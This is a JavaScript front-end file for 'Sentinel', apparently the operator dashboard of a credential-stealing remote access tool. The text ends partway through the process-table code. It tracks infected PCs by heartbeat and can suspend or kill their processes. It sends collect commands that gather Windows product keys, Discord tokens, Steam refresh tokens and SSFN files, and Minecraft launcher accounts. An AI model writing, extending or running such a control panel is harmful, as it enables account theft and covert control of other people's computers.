/* Sentinel — machines table + PC detail by category
   (System, Network, Processes, Discord, Steam, Minecraft).
   English UI, sortable process columns, locked categories for viewers,
   offline PCs kept in memory (localStorage) across server restarts. */
(function () {
  var rowsEl = document.getElementById('rows');
  if (!rowsEl) return;

  var tableCard = document.getElementById('table-card');
  var emptyBox = document.getElementById('empty');
  var noRes = document.getElementById('nores');
  var banner = document.getElementById('conn-banner');
  var refreshTxt = document.getElementById('refresh-txt');
  var liveDot = document.getElementById('live-dot');
  var searchInput = document.getElementById('search');
  var chipsBox = document.getElementById('chips');

  var table = document.getElementById('machines-table');
  var ROLE = table ? (table.dataset.role || 'viewer') : 'viewer';
  var IS_ADMIN = ROLE === 'admin';
  var CSRF = table ? table.dataset.csrf : '';
  var PERMS = {};
  try { PERMS = JSON.parse(table ? (table.dataset.perms || '{}') : '{}') || {}; } catch (e) { PERMS = {}; }
  if (IS_ADMIN) PERMS = { cats: ['sysinfo', 'reseau', 'processus', 'discord', 'steam', 'minecraft'], delete_machine: true, proc_actions: true };
  var CAN_DELETE = !!PERMS.delete_machine;
  var CAN_PROC = !!PERMS.proc_actions;
  function canViewCat(cat) { return (PERMS.cats || []).indexOf(cat) !== -1; }

  var REFRESH_MS = 5000;
  var CACHE_KEY = 'sentinel.machines.v1';
  var USERS_KEY = 'sentinel.users.v1';
  var state = { machines: [], threshold: 30, offset: 0, lastFetch: 0, connected: false, filter: 'all', q: '', hint: 10, restored: false };
  var rows = new Map();

  function $(id) { return document.getElementById(id); }
  function nowSec() { return Date.now() / 1000 + state.offset; }

  function loadCache() {
    try { return JSON.parse(localStorage.getItem(CACHE_KEY) || '[]') || []; } catch (e) { return []; }
  }
  function saveCache(list) {
    try { localStorage.setItem(CACHE_KEY, JSON.stringify(list.slice(0, 500))); } catch (e) { /* private mode */ }
  }
  function cacheIndex() {
    var idx = {};
    loadCache().forEach(function (m) { idx[m.machine_id] = m; });
    return idx;
  }

  function fmtDur(s) {
    if (!isFinite(s) || s < 0) return '–';
    s = Math.floor(s);
    if (s < 60) return s + ' s';
    var m = Math.floor(s / 60);
    if (m < 60) return m + ' min ' + String(s % 60).padStart(2, '0') + ' s';
    var h = Math.floor(m / 60);
    if (h < 24) return h + ' h ' + String(m % 60).padStart(2, '0') + ' min';
    return Math.floor(h / 24) + ' d ' + (h % 24) + ' h';
  }

  var fmtTime = new Intl.DateTimeFormat('en-GB', { hour: '2-digit', minute: '2-digit', second: '2-digit' });
  var fmtDay = new Intl.DateTimeFormat('en-GB', { day: '2-digit', month: '2-digit', hour: '2-digit', minute: '2-digit', second: '2-digit' });
  function fmtLast(ts) {
    var d = new Date(ts * 1000);
    return (d.toDateString() === new Date().toDateString() ? fmtTime : fmtDay).format(d);
  }

  function setConnected(ok) {
    state.connected = ok;
    banner.classList.toggle('hidden', ok);
    liveDot.classList.toggle('dot-ok', ok);
    liveDot.classList.toggle('dot-bad', !ok);
  }

  function mergeMachines(serverList) {
    var idx = cacheIndex();
    var merged = [];
    var seen = {};
    serverList.forEach(function (m) {
      idx[m.machine_id] = m;
      seen[m.machine_id] = true;
      merged.push(m);
    });
    Object.keys(idx).forEach(function (id) {
      if (!seen[id]) merged.push(idx[id]);
    });
    var flat = merged.map(function (m) { return Object.assign({}, m); });
    saveCache(flat);
    return flat;
  }
  function forgetMachine(id) {
    var list = loadCache().filter(function (m) { return m.machine_id !== id; });
    saveCache(list);
  }

  async function fetchMachines() {
    try {
      var r = await fetch('/api/machines', { headers: { 'Accept': 'application/json' }, cache: 'no-store' });
      if (r.status === 401) { window.location.href = '/login'; return; }
      if (!r.ok) throw new Error('HTTP ' + r.status);
      var data = await r.json();
      state.machines = mergeMachines(data.machines || []);
      state.threshold = data.threshold || 30;
      state.hint = data.heartbeat_hint || 10;
      state.offset = data.now ? data.now - Date.now() / 1000 : 0;
      state.lastFetch = Date.now();
      setConnected(true);
      render();
      maybeRestore();
    } catch (e) {
      setConnected(false);
    }
  }

  async function maybeRestore() {
    if (state.restored || !IS_ADMIN) return;
    state.restored = true;
    try {
      var st = await fetch('/api/state', { cache: 'no-store', headers: { 'Accept': 'application/json' } });
      if (!st.ok) { state.restored = false; return; }
      var info = await st.json();
      if (!info.ok) return;
      var users = null;
      try { users = JSON.parse(localStorage.getItem(USERS_KEY) || 'null'); } catch (e) { users = null; }
      if (info.users_count <= 1 && users && users.length) {
        var r = await fetch('/api/restore', {
          method: 'POST',
          headers: { 'Content-Type': 'application/json', 'X-CSRF-Token': CSRF, 'Accept': 'application/json' },
          body: JSON.stringify({ users: users, machines: loadCache() })
        });
        if (r.ok) fetchMachines();
      }
      var ur = await fetch('/api/users', { cache: 'no-store', headers: { 'Accept': 'application/json' } });
      if (ur.ok) {
        var ud = await ur.json();
        if (ud.ok && Array.isArray(ud.users) && ud.users.length) {
          try { localStorage.setItem(USERS_KEY, JSON.stringify(ud.users)); } catch (e) { /* private mode */ }
        }
      }
    } catch (e) { state.restored = false; }
  }

  function isOnline(m, t) { return t - m.last_seen <= state.threshold; }

  function visibleMachines(t) {
    var q = state.q.trim().toLowerCase();
    var list = state.machines.filter(function (m) {
      var on = isOnline(m, t);
      if (state.filter === 'online' && !on) return false;
      if (state.filter === 'offline' && on) return false;
      if (!q) return true;
      return [m.name, m.os_user, m.ip, m.os_info].some(function (v) {
        return (v || '').toLowerCase().indexOf(q) !== -1;
      });
    });
    list.sort(function (a, b) {
      var oa = isOnline(a, t), ob = isOnline(b, t);
      if (oa !== ob) return oa ? -1 : 1;
      return b.last_seen - a.last_seen;
    });
    return list;
  }

  function cell(tr, cls) {
    var td = document.createElement('td');
    if (cls) td.className = cls;
    tr.appendChild(td);
    return td;
  }

  function buildRow(m) {
    var tr = document.createElement('tr');
    tr.dataset.id = m.machine_id;

    var tdState = cell(tr, 'c-state');
    var dot = document.createElement('i');
    dot.className = 'dot';
    var stateTxt = document.createElement('span');
    tdState.appendChild(dot);
    tdState.appendChild(stateTxt);

    var tdName = cell(tr, 'c-name');
    var name = document.createElement('span');
    name.className = 'strong';
    var id = document.createElement('span');
    id.className = 'sub num';
    tdName.appendChild(name);
    tdName.appendChild(id);

    var tdUser = cell(tr);
    var tdOs = cell(tr);
    var tdIp = cell(tr, 'num');
    var tdDur = cell(tr, 'tnum');
    var tdUp = cell(tr, 'tnum muted');
    var del = null;
    if (CAN_DELETE) {
      var tdAct = cell(tr, 'td-actions');
      del = document.createElement('button');
      del.type = 'button';
      del.className = 'icon-btn row-del';
      del.setAttribute('aria-label', 'Delete this machine');
      del.title = 'Delete this machine';
      del.innerHTML = '<svg class="ic" aria-hidden="true"><use href="#i-trash"/></svg>';
      del.addEventListener('click', function () { deleteMachine(tr.dataset.id, tr._els.name.textContent); });
      tdAct.appendChild(del);
    }

    tr._els = { dot: dot, stateTxt: stateTxt, name: name, id: id, user: tdUser, os: tdOs, ip: tdIp, dur: tdDur, up: tdUp };

    tr.addEventListener('click', function (ev) {
      if (ev.target.closest('.row-del')) return;
      var m = machineById(tr.dataset.id);
      if (m) openModal(m);
    });

    return tr;
  }

  async function deleteMachine(id, name) {
    if (!window.appConfirm) return rawDelete(id);
    var ok = await window.appConfirm({
      title: 'Delete machine',
      message: 'Remove "' + name + '" from the list? If the script still runs on this PC, it will reappear at its next signal.',
      confirmText: 'Delete'
    });
    if (!ok) return;
    rawDelete(id);
  }
  async function rawDelete(id) {
    try {
      var r = await fetch('/api/machines/' + encodeURIComponent(id), {
        method: 'DELETE',
        headers: { 'X-CSRF-Token': CSRF, 'Accept': 'application/json' }
      });
      if (r.status === 401) { window.location.href = '/login'; return; }
      if (!r.ok) throw new Error('HTTP ' + r.status);
      forgetMachine(id);
      state.machines = state.machines.filter(function (m) { return m.machine_id !== id; });
      render();
    } catch (e) {
      window.alert('Deletion failed. Reload the page and try again.');
    }
  }

  function updateRow(tr, m, t) {
    var e = tr._els;
    var since = Math.max(t - m.last_seen, 0);
    var on = since <= state.threshold;

    tr.classList.toggle('is-off', !on);
    e.dot.className = 'dot ' + (on ? 'dot-ok' : 'dot-bad');
    e.stateTxt.textContent = on ? 'Online' : 'Offline';
    e.name.textContent = m.name || 'Unknown-PC';
    e.id.textContent = String(m.machine_id).slice(0, 8);
    e.user.textContent = m.os_user || '—';
    e.user.classList.toggle('muted', !m.os_user);
    e.os.textContent = m.os_info || '—';
    e.ip.textContent = m.ip || '—';
    e.dur.title = m.last_seen ? 'Last seen: ' + fmtLast(m.last_seen) : '';
    e.dur.textContent = on ? fmtDur(since) + ' ago' : 'down for ' + fmtDur(since);

    if (m.client_started_at > 0 && on) {
      e.up.textContent = fmtDur(t - m.client_started_at);
    } else {
      e.up.textContent = '—';
    }
  }

  function render() {
    var t = nowSec();
    var total = state.machines.length;
    var online = state.machines.filter(function (m) { return isOnline(m, t); }).length;
    var offline = total - online;

    $('stat-total').textContent = total;
    $('stat-online').textContent = online;
    $('stat-offline').textContent = offline;
    $('c-all').textContent = total;
    $('c-on').textContent = online;
    $('c-off').textContent = offline;
    document.title = '(' + online + '/' + total + ') Machines — Sentinel';

    emptyBox.classList.toggle('hidden', total !== 0);
    tableCard.classList.toggle('hidden', total === 0);
    if (total === 0) { rowsEl.innerHTML = ''; rows.clear(); return; }

    var list = visibleMachines(t);
    noRes.classList.toggle('hidden', list.length !== 0);

    var wanted = {};
    list.forEach(function (m) { wanted[m.machine_id] = true; });
    rows.forEach(function (el, id) {
      if (!wanted[id]) { el.remove(); rows.delete(id); }
    });

    list.forEach(function (m, i) {
      var tr = rows.get(m.machine_id);
      if (!tr) { tr = buildRow(m); rows.set(m.machine_id, tr); }
      updateRow(tr, m, t);
      if (rowsEl.children[i] !== tr) rowsEl.insertBefore(tr, rowsEl.children[i] || null);
    });

    syncModal();
  }

  function tick() {
    if (state.lastFetch) {
      refreshTxt.textContent = state.connected
        ? 'Updated ' + Math.round((Date.now() - state.lastFetch) / 1000) + ' s ago'
        : 'Reconnecting…';
    }
    render();
  }

  searchInput.addEventListener('input', function () { state.q = this.value; render(); });
  chipsBox.addEventListener('click', function (ev) {
    var btn = ev.target.closest('.seg-btn');
    if (!btn) return;
    chipsBox.querySelectorAll('.seg-btn').forEach(function (b) { b.classList.remove('active'); });
    btn.classList.add('active');
    state.filter = btn.dataset.f;
    render();
  });

  /* ================= PC detail (modal) ================= */

  var pcm = {
    backdrop: document.getElementById('pc-modal'),
    title: document.getElementById('pcm-title'),
    sub: document.getElementById('pcm-sub'),
    close: document.getElementById('pcm-close'),
    menu: document.querySelector('#pc-modal .pcm-menu'),
    content: document.getElementById('pcm-content')
  };
  var pm = { machineId: null, timer: null, cat: null, awaiting: false, procs: [], total: 0, mode: '', q: '', sort: { key: 'pid', dir: 1 } };

  var CATS = {
    sysinfo:   { label: 'System',    icon: 'chip',      desc: 'PC name, MAC address, Windows key, processor, graphics card and storage (C:).' },
    reseau:    { label: 'Network',   icon: 'globe',     desc: 'Adapters with IPv4 / IPv6 addresses, subnet mask, gateway and DNS servers.' },
    processus: { label: 'Processes', icon: 'monitor',   desc: 'Sortable process list: click a column header; pause, resume or kill each process.' },
    discord:   { label: 'Discord',   icon: 'discord',   desc: 'Discord tokens and account details (Discord, Canary, PTB, Dev installs).' },
    steam:     { label: 'Steam',     icon: 'steam',     desc: 'Steam accounts, refresh tokens and SSFN files found on this PC.' },
    minecraft: { label: 'Minecraft', icon: 'minecraft', desc: 'Minecraft accounts from Lunar, Prism, HMCL, Modrinth, Badlion, CurseForge, ...' }
  };
  var CAT_LABEL = {
    sysinfo: 'System', reseau: 'Network', processus: 'Processes',
    discord: 'Discord', steam: 'Steam', minecraft: 'Minecraft'
  };

  var SYS_FIELDS = [
    ['pc_name', 'PC name'],
    ['mac', 'MAC address'],
    ['win_key', 'Windows key'],
    ['cpu', 'Processor'],
    ['gpu', 'Graphics card'],
    ['disk', 'Storage (C:)']
  ];

  var STATUS_EN = {
    running: 'Running', stopped: 'Suspended', zombie: 'Zombie', sleeping: 'Sleeping',
    idle: 'Idle', dead: 'Finished', waiting: 'Waiting', locked: 'Locked',
    'disk-sleep': 'Disk sleep', 'tracing-stop': 'Tracing stop', unknown: 'Unknown'
  };
  var ACTION_DONE = { pause: 'suspended', resume: 'resumed', stop: 'killed' };

  function machineById(id) {
    return state.machines.find(function (m) { return m.machine_id === id; }) || null;
  }

  function stopPolling() {
    if (pm.timer) { clearInterval(pm.timer); pm.timer = null; }
  }

  function syncModalHead() {
    var m = machineById(pm.machineId);
    if (!m) return;
    pcm.title.textContent = m.name || 'Unknown-PC';
    while (pcm.sub.firstChild) pcm.sub.removeChild(pcm.sub.firstChild);
    var on = isOnline(m, nowSec());
    var dot = document.createElement('i');
    dot.className = 'dot ' + (on ? 'dot-ok' : 'dot-bad');
    pcm.sub.appendChild(dot);
    [['#' + String(m.machine_id).slice(0, 8), 'num'],
     [on ? 'Online' : 'Offline', ''],
     [m.os_user || '', ''],
     [m.os_info || '', ''],
     [m.ip || '', 'num']].forEach(function (p) {
      if (!p[0]) return;
      var s = document.createElement('span');
      if (p[1]) s.className = p[1];
      s.textContent = p[0];
      pcm.sub.appendChild(s);
    });
  }

  function syncModal() {
    if (!pm.machineId) return;
    if (!machineById(pm.machineId)) { closeModal(); return; }
    syncModalHead();
  }

  function markMenuLocks() {
    pcm.menu.querySelectorAll('.menu-item').forEach(function (b) {
      var cat = b.dataset.cat;
      var locked = !canViewCat(cat);
      b.classList.toggle('locked', locked);
      b.disabled = false;
    });
  }

  function openModal(m) {
    stopPolling();
    pm.machineId = m.machine_id;
    pm.awaiting = false;
    pm.cat = null;
    pm.procs = [];
    pm.total = 0;
    pm.q = '';
    pm.sort = { key: 'pid', dir: 1 };
    syncModalHead();
    markMenuLocks();
    pcm.menu.querySelectorAll('.menu-item').forEach(function (b) { b.classList.remove('active'); });
    pcm.content.innerHTML = '<p class="pcm-hint">Select a category.</p>';
    pcm.backdrop.classList.remove('hidden');
  }

  function closeModal() {
    stopPolling();
    pm.machineId = null;
    pm.awaiting = false;
    pm.cat = null;
    pm.procs = [];
    pcm.backdrop.classList.add('hidden');
    pcm.content.innerHTML = '';
  }

  pcm.close.addEventListener('click', closeModal);

  pcm.menu.addEventListener('click', function (ev) {
    var btn = ev.target.closest('.menu-item');
    if (!btn || !btn.dataset.cat) return;
    if (btn.classList.contains('locked')) {
      renderLocked();
      return;
    }
    selectCategory(btn.dataset.cat);
  });

  function iconHtml(name) {
    return '<svg class="ic" aria-hidden="true"><use href="#i-' + name + '"/></svg>';
  }

  function setMenuActive(cat) {
    pcm.menu.querySelectorAll('.menu-item').forEach(function (b) {
      b.classList.toggle('active', b.dataset.cat === cat);
    });
  }

  function renderLocked() {
    setMenuActive(null);
    pcm.content.innerHTML = '';
    var box = document.createElement('div');
    box.className = 'cat-prompt cat-locked';
    var ico = document.createElement('span');
    ico.className = 'cat-ico';
    ico.innerHTML = iconHtml('lock');
    var title = document.createElement('p');
    title.className = 'cat-title';
    title.textContent = 'Section locked';
    var desc = document.createElement('p');
    desc.className = 'cat-desc';
    desc.textContent = 'Your account does not have access to this category. Ask an administrator to grant it from the Users page.';
    box.appendChild(ico);
    box.appendChild(title);
    box.appendChild(desc);
    pcm.content.appendChild(box);
  }

  function showLoading(txt) {
    pcm.content.innerHTML = '';
    var box = document.createElement('div');
    box.className = 'pcm-loading';
    var dot = document.createElement('i');
    dot.className = 'dot dot-ok';
    var span = document.createElement('span');
    span.id = 'pcm-loading-txt';
    span.textContent = txt;
    box.appendChild(dot);
    box.appendChild(span);
    pcm.content.appendChild(box);
    var warn = document.createElement('div');
    warn.id = 'pcm-wait-warn';
    warn.className = 'notice notice-warn hidden';
    warn.textContent = 'This PC is currently offline — it will process the request when it comes back.';
    pcm.content.appendChild(warn);
  }

  function setLoadText(txt) {
    var el = document.getElementById('pcm-loading-txt');
    if (el) el.textContent = txt;
  }

  async function selectCategory(cat) {
    if (!pm.machineId || !CATS[cat] || !canViewCat(cat)) return;
    pm.cat = cat;
    pm.awaiting = false;
    pm.procs = [];
    pm.q = '';
    pm.sort = { key: 'pid', dir: 1 };
    stopPolling();
    setMenuActive(cat);
    showLoading('Loading…');
    try {
      var r = await fetch('/api/machines/' + encodeURIComponent(pm.machineId) + '/command?command=' + cat,
        { cache: 'no-store', headers: { 'Accept': 'application/json' } });
      if (r.status === 401) { window.location.href = '/login'; return; }
      if (!r.ok) throw new Error('HTTP ' + r.status);
      var data = await r.json();
      if (!data || !data.ok) throw new Error(data.error || 'invalid response');
      if (pm.cat !== cat) return;
      var c = data.command;
      if (!c) { renderPrompt(cat); return; }
      if (c.status === 'pending') { awaitPollView(cat); return; }
      if (c.status === 'done') { renderData(cat, c.result || {}, c.finished_at); return; }
      renderError(cat, c.error || 'The collect failed on this PC.');
    } catch (e) {
      if (pm.cat === cat) renderError(cat, 'Cannot read: ' + e.message);
    }
  }

  function renderPrompt(cat) {
    var meta = CATS[cat];
    pcm.content.innerHTML = '';
    var box = document.createElement('div');
    box.className = 'cat-prompt';
    var ico = document.createElement('span');
    ico.className = 'cat-ico';
    ico.innerHTML = iconHtml(meta.icon);
    var title = document.createElement('p');
    title.className = 'cat-title';
    title.textContent = meta.label;
    var desc = document.createElement('p');
    desc.className = 'cat-desc';
    desc.textContent = meta.desc;
    var btn = document.createElement('button');
    btn.type = 'button';
    btn.className = 'btn btn-primary btn-collect';
    btn.innerHTML = iconHtml('refresh') + '<span>Collect</span>';
    btn.addEventListener('click', function () { startCollect(cat); });
    box.appendChild(ico);
    box.appendChild(title);
    box.appendChild(desc);
    box.appendChild(btn);
    pcm.content.appendChild(box);
  }

  async function startCollect(cat) {
    if (!pm.machineId || pm.awaiting || !canViewCat(cat)) return;
    showLoading('Sending the request to the server…');
    try {
      var r = await fetch('/api/machines/' + encodeURIComponent(pm.machineId) + '/command', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json', 'X-CSRF-Token': CSRF, 'Accept': 'application/json' },
        body: JSON.stringify({ command: cat })
      });
      if (r.status === 401) { window.location.href = '/login'; return; }
      var data = await r.json().catch(function () { return {}; });
      if (!r.ok || !data.ok) throw new Error(data.error || ('HTTP ' + r.status));
    } catch (e) {
      renderError(cat, 'Request failed: ' + e.message);
      return;
    }
    pm.awaiting = true;
    if (!pm.machineId || pm.cat !== cat) { pm.awaiting = false; return; }
    awaitPollView(cat);
  }

  function awaitPollView(cat) {
    showLoading('Waiting for the PC — it will answer at its next signal (~' + state.hint + ' s)…');
    stopPolling();
    pollCategory(cat);
    pm.timer = setInterval(function () { pollCategory(cat); }, 2000);
  }

  function pollCategory(cat) {
    if (!pm.machineId || pm.cat !== cat) { stopPolling(); return; }
    syncModalHead();
    var m = machineById(pm.machineId);
    var warnEl = document.getElementById('pcm-wait-warn');
    if (warnEl) warnEl.classList.toggle('hidden', !m || isOnline(m, nowSec()));

    fetch('/api/machines/' + encodeURIComponent(pm.machineId) + '/command?command=' + cat,
        { cache: 'no-store', headers: { 'Accept': 'application/json' } })
      .then(function (r) {
        if (r.status === 401) { window.location.href = '/login'; return null; }
        return r.json();
      })
      .then(function (data) {
        if (!pm.machineId || pm.cat !== cat) return;
        if (!data || !data.ok) return;
        var c = data.command;
        if (!c) { stopPolling(); pm.awaiting = false; renderPrompt(cat); return; }
        if (c.status === 'pending') {
          setLoadText('Collect running on the PC…');
          return;
        }
        stopPolling();
        pm.awaiting = false;
        if (c.status === 'done') renderData(cat, c.result || {}, c.finished_at);
        else renderError(cat, c.error || 'The collect failed on this PC.');
      })
      .catch(function () { setLoadText('Connection lost — retrying…'); });
  }

  async function forgetCategory(cat) {
    if (!pm.machineId || !IS_ADMIN) return;
    var ok = await window.appConfirm({
      title: 'Forget data',
      message: 'Forget the latest "' + CAT_LABEL[cat] + '" data of this PC?',
      confirmText: 'Forget'
    });
    if (!ok) return;
    try {
      var r = await fetch('/api/machines/' + encodeURIComponent(pm.machineId) + '/command?command=' + cat, {
        method: 'DELETE',
        headers: { 'X-CSRF-Token': CSRF, 'Accept': 'application/json' }
      });
      if (r.status === 401) { window.location.href = '/login'; return; }
      if (!r.ok) throw new Error('HTTP ' + r.status);
      if (pm.cat === cat) renderPrompt(cat);
    } catch (e) {
      window.alert('Cannot forget. Reload the page and try again.');
    }
  }

  function buildDataHead(cat, result, finishedAt) {
    var head = document.createElement('div');
    head.className = 'info-head';
    var title = document.createElement('span');
    title.className = 'info-title';
    title.textContent = CAT_LABEL[cat];
    var right = document.createElement('div');
    right.className = 'head-actions';

    var time = document.createElement('span');
    time.className = 'info-time';
    time.textContent = 'latest data' + (finishedAt ? ' · collected at ' + fmtLast(finishedAt) : '');
    right.appendChild(time);

    var again = document.createElement('button');
    again.type = 'button';
    again.className = 'btn btn-sm';
    again.title = 'Run a new collect';
    again.innerHTML = iconHtml('refresh') + '<span>Re-collect</span>';
    again.addEventListener('click', function () { startCollect(cat); });
    right.appendChild(again);

    if (IS_ADMIN) {
      var forget = document.createElement('button');
      forget.type = 'button';
      forget.className = 'btn btn-sm btn-danger';
      forget.title = 'Clear the stored data';
      forget.innerHTML = iconHtml('trash') + '<span>Forget</span>';
      forget.addEventListener('click', function () { forgetCategory(cat); });
      right.appendChild(forget);
    }

    var copyAll = document.createElement('button');
    copyAll.type = 'button';
    copyAll.className = 'btn btn-sm copy-btn';
    copyAll.title = 'Copy all';
    copyAll.innerHTML = iconHtml('copy') + '<span>Copy all</span>';
    copyAll.addEventListener('click', function () { copyText(plainAll(cat, result), copyAll); });
    right.appendChild(copyAll);

    head.appendChild(title);
    head.appendChild(right);
    return head;
  }

  function renderData(cat, result, finishedAt) {
    pcm.content.innerHTML = '';
    pcm.content.appendChild(buildDataHead(cat, result, finishedAt));
    if (cat === 'sysinfo')        renderSystemGrid(result);
    else if (cat === 'reseau')    renderNetwork(result);
    else if (cat === 'processus') renderProcesses(result);
    else if (cat === 'discord')   renderDiscord(result);
    else if (cat === 'steam')     renderSteam(result);
    else if (cat === 'minecraft') renderMinecraft(result);
  }

  function renderError(cat, msg) {
    pm.awaiting = false;
    pcm.content.innerHTML = '';
    var n = document.createElement('div');
    n.className = 'notice notice-bad';
    n.innerHTML = iconHtml('alert');
    var s = document.createElement('span');
    s.textContent = msg;
    n.appendChild(s);
    pcm.content.appendChild(n);

    var box = document.createElement('div');
    box.className = 'cat-prompt cat-prompt-sm';
    var row = document.createElement('div');
    row.className = 'row-actions';
    var retry = document.createElement('button');
    retry.type = 'button';
    retry.className = 'btn btn-primary';
    retry.innerHTML = iconHtml('refresh') + '<span>Retry</span>';
    retry.addEventListener('click', function () { startCollect(cat); });
    row.appendChild(retry);
    if (IS_ADMIN) {
      var forget = document.createElement('button');
      forget.type = 'button';
      forget.className = 'btn btn-danger';
      forget.innerHTML = iconHtml('trash') + '<span>Forget</span>';
      forget.addEventListener('click', function () { forgetCategory(cat); });
      row.appendChild(forget);
    }
    box.appendChild(row);
    pcm.content.appendChild(box);
  }

  function isUnknown(v) {
    return !v || /^(unknown|not available|n\/a)$/i.test(v);
  }

  function appendInfoRow(grid, label, value, unknown) {
    var row = document.createElement('div');
    row.className = 'info-row';
    var lab = document.createElement('span');
    lab.className = 'info-label';
    lab.textContent = label;
    lab.title = label;
    var val = document.createElement('p');
    val.className = 'info-val';
    val.textContent = value;
    if (unknown) val.classList.add('unknown');
    var cp = document.createElement('button');
    cp.type = 'button';
    cp.className = 'icon-btn val-copy copy-btn';
    cp.title = 'Copy';
    cp.setAttribute('aria-label', 'Copy: ' + label);
    cp.innerHTML = iconHtml('copy');
    cp.addEventListener('click', function () { copyText(value, cp); });
    row.appendChild(lab);
    row.appendChild(val);
    row.appendChild(cp);
    grid.appendChild(row);
  }

  function renderSystemGrid(result) {
    result = result || {};
    var grid = document.createElement('div');
    grid.className = 'info-grid';
    SYS_FIELDS.forEach(function (f) {
      var raw = String(result[f[0]] == null ? '' : result[f[0]]).trim();
      var value = isUnknown(raw) ? (raw ? raw : 'Not available') : raw;
      appendInfoRow(grid, f[1], value, isUnknown(raw));
    });
    pcm.content.appendChild(grid);
  }

  /* ---------- Network category ---------- */
  function adapterRows(a) {
    var rows = [];
    if (a.mac) rows.push(['MAC address', a.mac]);
    if (a.ipv4) rows.push(['IPv4 address', a.ipv4 + (a.prefix ? '  (mask ' + maskFromPrefix(a.prefix) + ')' : '')]);
    if (a.ipv6) rows.push(['IPv6 address', a.ipv6]);
    if (a.gateway) rows.push(['Default gateway', a.gateway]);
    if (a.dns) rows.push(['DNS servers', a.dns]);
    if (a.desc && a.desc.toLowerCase() !== (a.name || '').toLowerCase()) rows.push(['Description', a.desc]);
    return rows;
  }

  function maskFromPrefix(prefix) {
    var n = parseInt(prefix, 10);
    if (isNaN(n) || n < 0 || n > 32) return '';
    var bin = '';
    for (var i = 0; i < 32; i++) bin += i < n ? '1' : '0';
    var parts = [];
    for (var j = 0; j < 4; j++) parts.push(parseInt(bin.substr(j * 8, 8), 2));
    return parts.join('.');
  }

  function adapterIsUp(a) {
    return /^(up|connected|operational)$/i.test(String(a.status || '').trim());
  }

  function adapterCard(a) {
    var card = document.createElement('div');
    card.className = 'adapter-card';
    var head = document.createElement('div');
    head.className = 'adapter-head';
    var nm = document.createElement('span');
    nm.className = 'adapter-name strong';
    nm.textContent = a.name || 'Adapter';
    head.appendChild(nm);
    if (a.status) {
      var st = document.createElement('span');
      st.className = 'tag ' + (adapterIsUp(a) ? 'tag-up' : 'tag-down');
      st.textContent = adapterIsUp(a) ? 'Up' : a.status;
      head.appendChild(st);
    }
    card.appendChild(head);
    var grid = document.createElement('div');
    grid.className = 'info-grid info-grid-sm';
    var rows = adapterRows(a);
    if (!rows.length) {
      var p = document.createElement('p');
      p.className = 'adapter-none muted';
      p.textContent = 'No IP address on this adapter.';
      card.appendChild(p);
      return card;
    }
    rows.forEach(function (r) { appendInfoRow(grid, r[0], r[1], false); });
    card.appendChild(grid);
    return card;
  }

  function renderNetwork(result) {
    result = result || {};
    var wrap = document.createElement('div');
    wrap.className = 'net-wrap';

    if (Array.isArray(result.adapters) && result.adapters.length) {
      var up = result.adapters.filter(adapterIsUp);
      var down = result.adapters.filter(function (a) { return !adapterIsUp(a); });
      up.forEach(function (a) { wrap.appendChild(adapterCard(a)); });
      down.forEach(function (a) { wrap.appendChild(adapterCard(a)); });
    } else {
      var raw = String(result.ips == null ? '' : result.ips).trim();
      var grid = document.createElement('div');
      grid.className = 'info-grid';
      if (isUnknown(raw)) {
        appendInfoRow(grid, 'IP addresses', raw || 'Not available', true);
      } else {
        var added = 0;
        raw.split('\n').forEach(function (line) {
          line = line.trim();
          if (!line) return;
          var idx = line.indexOf(': ');
          var label = idx > 0 ? line.slice(0, idx) : 'IP address';
          var value = idx > 0 ? line.slice(idx + 2).trim() : line;
          if (!value) return;
          appendInfoRow(grid, label, value, false);
          added++;
        });
        if (!added) appendInfoRow(grid, 'IP addresses', raw, false);
      }
      wrap.appendChild(grid);
    }
    pcm.content.appendChild(wrap);
  }

  /* ---------- Processes ---------- */
  function fmtPct(v) {
    if (v == null) return '—';
    return Number(v).toFixed(1) + ' %';
  }
  function fmtMem(mb) {
    if (mb == null) return '—';
    return Number(mb).toFixed(1) + ' MB';
  }

  var PROC_COLS = [
    { key: 'pid', label: 'PID', type: 'num' },
    { key: 'name', label: 'Name', type: 'txt' },
    { key: 'user', label: 'User', type: 'txt' },
    { key: 'cpu', label: 'CPU', type: 'num' },
    { key: 'mem_mb', label: 'Memory', type: 'num' },
    { key: 'status', label: 'State', type: 'txt' }
  ];

  function procSortValue(p, key, type) {
    if (type === 'num') {
      var v = p[key];
      return v == null ? -1 : Number(v);
    }
    if (key === 'status') return STATUS_EN[p.status] || p.status || '';
    return String(p[key] || '');
  }

  function sortProcs(list) {
    var key = pm.sort.key, dir = pm.sort.dir;
    var col = PROC_COLS.find(function (c) { return c.key === key; }) || PROC_COLS[0];
    list.sort(function (a, b) {
      var va = procSortValue(a, col.key, col.type);
      var vb = procSortValue(b, col.key, col.type);
      if (col.type === 'num') return (va - vb) * dir;
      return va.localeCompare(vb, undefined, { sensitivity: 'base', numeric: true }) * dir;
    });
    return list;
  }

  function renderProcesses(result) {
    pm.procs = Array.isArray(result.processes) ? result.processes : [];
    pm.total = result.count != null ? result.count : pm.procs.length;
    pm.mode = result.mode === 'tasklist' ? 'tasklist' : 'psutil';
    pm.q = '';
    pm.sort = { key: 'pid', dir: 1 };

    var noticeBox = document.createElement('div');
    noticeBox.id = 'proc-notice';
    pcm.content.appendChild(noticeBox);

    var bar = document.createElement('div');
    bar.className = 'proc-bar';
    var search = document.createElement('input');
    search.type = 'search';
    search.className = 'proc-search';
    search.placeholder = 'Filter by name, PID or user';
    search.autocomplete = 'off';
    search.addEventListener('input', function () { pm.q = this.value; renderProcTable(); });
    var count = document.createElement('span');
    count.className = 'proc-count';
    count.id = 'proc-count';
    bar.appendChild(search);
    bar.appendChild(count);
    pcm.content.appendChild(bar);

    var wrap = document.createElement('div');
    wrap.className = 'proc-wrap';
    var ptable = document.createElement('table');
    ptable.className = 'proc-table';
    var thead = document.createElement('thead');
    var hr = document.createElement('tr');
    PROC_COLS.forEach(function (col) {
      var th = document.createElement('th');
      th.className = 'th-sort';
      th.dataset.key = col.key;
      th.setAttribute('role', 'columnheader');
      th.setAttribute('aria-label', 'Sort by ' + col.label);
      th.addEventListener('click', function () {
        if (pm.sort.key === col.key) pm.sort.dir = -pm.sort.dir;
        else pm.sort = { key: col.key, dir: col.type === 'num' ? 1 : 1 };
        renderProcTable();
      });
      hr.appendChild(th);
    });
    if (CAN_PROC) {
      var thA = document.createElement('th');
      thA.className = 'th-actions';
      thA.textContent = 'Actions';
      hr.appendChild(thA);
    }
    thead.appendChild(hr);
    ptable.appendChild(thead);
